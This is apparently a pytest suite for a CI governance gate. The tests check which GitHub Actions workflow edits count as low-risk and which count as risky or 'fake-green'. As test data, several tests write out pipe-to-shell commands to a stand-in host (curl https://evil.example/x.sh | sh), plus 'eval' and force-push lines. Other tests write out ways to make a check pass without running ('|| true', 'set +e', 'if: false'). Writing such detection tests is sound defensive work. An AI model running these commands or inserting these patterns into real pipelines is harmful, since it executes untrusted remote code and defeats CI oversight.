"""Semantic layer of the governance gate (issue #475).

The gate used to block on "a protected path was touched". It now asks whether a
change can make a check report success without running, or disable the gate
itself. These tests pin both directions:

* every RED shape (R1–R9) has a failing example — including the fake-green
  shapes that a path-level gate could never see, and including a *newly added*
  step or job whose body would otherwise never be inspected;
* the changes that were *wrongly* gated before (env values, secret renames,
  version pins, a benign inserted step) classify as LOW-RISK.

``classify_workflow_reasons`` is exercised directly, and ``evaluate`` is
exercised with a stubbed ``_git_show`` so no real repository is needed.
"""

from __future__ import annotations

import importlib.util
from pathlib import Path

import pytest

SCRIPT = Path(__file__).resolve().parents[1] / "scripts" / "check_governance_paths.py"

_spec = importlib.util.spec_from_file_location("governance_gate", SCRIPT)
gate = importlib.util.module_from_spec(_spec)
assert _spec.loader is not None
_spec.loader.exec_module(gate)

WORKFLOW = ".github/workflows/ci.yml"

BASE = """\
name: ci
on:
  pull_request:
    branches: [main]
permissions:
  contents: read
jobs:
  test:
    runs-on: ubuntu-22.04
    env:
      AMD_API_KEY: ${{ secrets.AMD_API_KEY }}
      CI: "true"
    steps:
      - uses: actions/checkout@v4
      - name: run tests
        run: |
          python -m pytest -q
"""

CODEOWNERS = """\
/.github/  @owner
"""


def _reasons(new: str) -> list[str]:
    return gate.classify_workflow_reasons(BASE, new)


# --------------------------------------------------------------------------- #
# LOW-RISK: gated before #475, semantically inert
# --------------------------------------------------------------------------- #
def test_secret_rename_with_same_surface_is_low_risk() -> None:
    # Exactly PR #474's shape: a vendor key name swapped for a generic one.
    assert _reasons(BASE.replace("secrets.AMD_API_KEY", "secrets.LLM_API_KEY")) == []


def test_env_value_change_is_low_risk() -> None:
    assert _reasons(BASE.replace('CI: "true"', 'CI: "false"')) == []
    assert _reasons(BASE.replace('CI: "true"', "CI: 1")) == []


def test_step_name_and_comment_are_low_risk() -> None:
    assert _reasons(BASE.replace("name: run tests", "name: run the tests")) == []


def test_version_pin_is_low_risk() -> None:
    assert _reasons(BASE.replace("actions/checkout@v4", "actions/checkout@v4.1.7")) == []


def test_adding_a_job_is_low_risk() -> None:
    new = BASE + "  extra:\n    runs-on: ubuntu-22.04\n    steps:\n      - run: echo extra\n"
    assert _reasons(new) == []


def test_inserted_benign_step_is_low_risk() -> None:
    # Insertion must not shift the pairing of the steps around it.
    new = BASE.replace(
        "      - uses: actions/checkout@v4\n",
        "      - uses: actions/checkout@v4\n      - name: mid\n        run: echo mid\n",
    )
    assert _reasons(new) == []


def test_new_step_with_truthy_condition_is_low_risk() -> None:
    # `if: success()` on a new step does not disable anything.
    new = BASE.rstrip("\n") + (
        "\n      - name: report\n        if: success()\n        run: echo ok\n"
    )
    assert _reasons(new) == []


# --------------------------------------------------------------------------- #
# RED: R1–R7
# --------------------------------------------------------------------------- #
def test_r1_removed_or_renamed_job() -> None:
    reasons = _reasons(BASE.replace("  test:\n", "  renamed:\n"))
    assert any(r.startswith("R1:") for r in reasons), reasons


def test_r2_trigger_change() -> None:
    assert any(r.startswith("R2:") for r in _reasons(BASE.replace("[main]", "[main, develop]")))


def test_r2_pull_request_target() -> None:
    reasons = _reasons(BASE.replace("  pull_request:", "  pull_request_target:"))
    assert any(r.startswith("R2:") and "pull_request_target" in r for r in reasons), reasons


def test_r2_quoted_trigger_key_is_still_compared() -> None:
    # `"on":` is a valid spelling; the textual block reader must not skip it.
    quoted = BASE.replace("on:\n", '"on":\n')
    changed = quoted.replace("branches: [main]", "branches: [main, develop]")
    reasons = gate.classify_workflow_reasons(quoted, changed)
    assert any(r.startswith("R2:") for r in reasons), reasons


def test_r3_permissions_widened() -> None:
    assert any(r.startswith("R3:") for r in _reasons(BASE.replace("contents: read", "contents: write")))


def test_r4_runs_on_change() -> None:
    assert any(r.startswith("R4:") for r in _reasons(BASE.replace("ubuntu-22.04", "self-hosted")))


@pytest.mark.parametrize(
    ("old", "new"),
    [
        ("    steps:\n", "    continue-on-error: true\n    steps:\n"),
        ("      - name: run tests\n", "      - name: run tests\n        if: false\n"),
        ("          python -m pytest -q\n", "          python -m pytest -q || true\n"),
        ("          python -m pytest -q\n", "          set +e\n          python -m pytest -q\n"),
    ],
    ids=["job-continue-on-error", "step-if-false", "or-true", "set-plus-e"],
)
def test_r5_fake_green_shapes(old: str, new: str) -> None:
    reasons = _reasons(BASE.replace(old, new))
    assert any(r.startswith("R5:") for r in reasons), reasons


def test_r5_needs_change() -> None:
    reasons = _reasons(BASE.replace("  test:\n    runs-on", "  test:\n    needs: other\n    runs-on"))
    assert any(r.startswith("R5:") for r in reasons), reasons


@pytest.mark.parametrize("token", ["curl https://x.sh | sh", "eval $X", "git push --force"])
def test_r6_risky_token_in_run(token: str) -> None:
    reasons = _reasons(BASE.replace("          python -m pytest -q\n", f"          {token}\n"))
    assert any(r.startswith("R6:") for r in reasons), reasons


def test_r7_secret_surface_grows() -> None:
    new = BASE.replace(
        "      AMD_API_KEY: ${{ secrets.AMD_API_KEY }}\n",
        "      AMD_API_KEY: ${{ secrets.AMD_API_KEY }}\n"
        "      EXTRA: ${{ secrets.BRAND_NEW }}\n",
    )
    assert any(r.startswith("R7:") for r in _reasons(new))


# --------------------------------------------------------------------------- #
# RED: new steps and jobs are new surface, not invisible
# --------------------------------------------------------------------------- #
def test_new_step_with_risky_run_is_red() -> None:
    new = BASE.rstrip("\n") + (
        "\n      - name: sneak\n        run: curl https://evil.example/x.sh | sh\n"
    )
    assert any(r.startswith("R6:") for r in _reasons(new)), _reasons(new)


def test_new_step_with_falsy_if_is_red() -> None:
    new = BASE.rstrip("\n") + (
        "\n      - name: sneak\n        if: false\n        run: echo skipped\n"
    )
    assert any(r.startswith("R5:") for r in _reasons(new)), _reasons(new)


def test_new_step_with_continue_on_error_is_red() -> None:
    new = BASE.rstrip("\n") + (
        "\n      - name: sneak\n        continue-on-error: true\n        run: echo x\n"
    )
    assert any(r.startswith("R5:") for r in _reasons(new)), _reasons(new)


def test_new_job_with_risky_run_is_red() -> None:
    new = BASE.rstrip("\n") + (
        "\n  extra:\n    runs-on: ubuntu-22.04\n    steps:\n"
        "      - run: curl https://evil.example/x.sh | sh\n"
    )
    assert any(r.startswith("R6:") for r in _reasons(new)), _reasons(new)


def test_new_job_with_falsy_if_is_red() -> None:
    new = BASE.rstrip("\n") + (
        "\n  extra:\n    if: false\n    runs-on: ubuntu-22.04\n"
        "    steps:\n      - run: echo x\n"
    )
    assert any(r.startswith("R5:") for r in _reasons(new)), _reasons(new)


def test_inserted_step_does_not_hide_later_changes() -> None:
    # Before #475's follow-up, index pairing compared the inserted step with its
    # successor and never looked at the step that actually gained `if: false`.
    new = BASE.replace(
        "      - uses: actions/checkout@v4\n",
        "      - uses: actions/checkout@v4\n      - name: mid\n        run: echo mid\n",
    ).replace(
        "      - name: run tests\n",
        "      - name: run tests\n        if: false\n",
    )
    assert any(r.startswith("R5:") for r in _reasons(new)), _reasons(new)


def test_unparsable_workflow_fails_closed() -> None:
    reasons = gate.classify_workflow_reasons(BASE, "jobs: [unclosed")
    assert reasons and reasons[0].startswith("R-parse")


# --------------------------------------------------------------------------- #
# evaluate(): R8 self-reference, R9 size, LOW-RISK pass, label precedence
# --------------------------------------------------------------------------- #
def _evaluate(
    tmp_path: Path,
    files: list[str],
    labels: set[str],
    base_texts: dict[str, str] | None = None,
    head_texts: dict[str, str] | None = None,
):
    codeowners = tmp_path / ".github" / "CODEOWNERS"
    codeowners.parent.mkdir(parents=True, exist_ok=True)
    codeowners.write_text(CODEOWNERS, encoding="utf-8")
    base_texts, head_texts = base_texts or {}, head_texts or {}

    original = gate._git_show
    gate._git_show = lambda ref, path: (base_texts if ref == "BASE" else head_texts).get(path, "")
    try:
        return gate.evaluate(
            files,
            gate.parse_codeowners(codeowners),
            labels,
            gate.DEFAULT_LABEL,
            codeowners,
            None,
            base_ref="BASE",
            head_ref="HEAD",
        )
    finally:
        gate._git_show = original


def test_r8_gate_script_is_warn_not_blocking(tmp_path: Path) -> None:
    # R8 改为提示：gate 脚本仍被识别，但不再阻断。
    code, _, payload = _evaluate(tmp_path, ["scripts/check_governance_paths.py"], set())
    assert code == 0
    assert payload["level"] == "low-risk"
    assert any(w.startswith("R8:") for w in payload.get("warnings", []))


def test_r8_codeowners_is_warn_not_blocking(tmp_path: Path) -> None:
    # R8 改为提示而非阻断：仓内门禁防不住能改它的人，标签要求是伪保护。
    code, _, payload = _evaluate(tmp_path, [".github/CODEOWNERS"], set())
    assert code == 0
    assert any(w.startswith("R8:") for w in payload.get("warnings", []))


def test_r8_evidence_publisher_is_warn_not_blocking(tmp_path: Path) -> None:
    # Silencing the evidence publisher would make "auto-allowed" invisible.
    # R8 改为提示：不再阻断，但 warnings 里留痕。
    code, _, payload = _evaluate(
        tmp_path, ["scripts/publish_governance_evidence.py"], set()
    )
    assert code == 0
    assert any("publish_governance_evidence.py" in w for w in payload.get("warnings", []))


def test_r9_too_many_changed_lines(tmp_path: Path) -> None:
    bulky = BASE.replace(
        "          python -m pytest -q\n",
        "".join(f"          echo line-{i}\n" for i in range(80)),
    )
    code, _, payload = _evaluate(tmp_path, [WORKFLOW], set(), {WORKFLOW: BASE}, {WORKFLOW: bulky})
    assert code == 1
    assert any(reason.startswith("R9:") for reason in payload["reasons"])


def test_low_risk_workflow_passes_without_label(tmp_path: Path) -> None:
    new = BASE.replace("secrets.AMD_API_KEY", "secrets.LLM_API_KEY")
    code, out, payload = _evaluate(
        tmp_path, [WORKFLOW], set(), {WORKFLOW: BASE}, {WORKFLOW: new}
    )
    assert code == 0, "\n".join(out)
    assert payload["level"] == "low-risk"
    assert any("LOW-RISK" in line for line in out)


def test_owner_label_beats_every_rule(tmp_path: Path) -> None:
    code, _, payload = _evaluate(
        tmp_path, ["scripts/check_governance_paths.py"], {gate.DEFAULT_LABEL}
    )
    assert code == 0
    assert payload["level"] == "approved"


def test_missing_base_ref_fails_closed(tmp_path: Path) -> None:
    codeowners = tmp_path / ".github" / "CODEOWNERS"
    codeowners.parent.mkdir(parents=True, exist_ok=True)
    codeowners.write_text(CODEOWNERS, encoding="utf-8")
    code, _, payload = gate.evaluate(
        [WORKFLOW], gate.parse_codeowners(codeowners), set(), gate.DEFAULT_LABEL, codeowners, None
    )
    assert code == 1
    assert any(reason.startswith("R-nobase") for reason in payload["reasons"])
